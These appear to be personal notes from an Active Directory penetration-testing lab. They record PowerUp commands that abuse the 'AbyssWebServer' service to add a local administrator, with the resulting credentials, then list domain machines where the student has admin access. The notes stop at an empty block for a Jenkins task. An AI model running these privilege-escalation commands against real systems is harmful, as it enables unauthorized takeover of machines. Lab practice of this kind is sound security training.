**Exploit a service on dcorp-studentx and elevate privileges to local administrator.** 
```
. .\PowerUp.ps1
Invoke-AllChecks
```
>AbyssWebServer 

```powershell
Invoke-ServiceAbuse -Name 'AbyssWebServer'
```
![[Pasted image 20260823172252.png]]
> john:Password123! as a Local Admin

**Identify a machine in the domain where studentx has local administrative access.**
```powershell
Find-LocalAdminAccess -Verbose
```
>`dcorp-ci`
>`dcorp-adminsrv`
>`dcorp-appsrv`
>`dcorp-mgmt`

**Using privileges of a user on Jenkins on 172.16.3.11:8080, get admin privileges on 172.16.3.11 - the dcorp-ci server**
```

```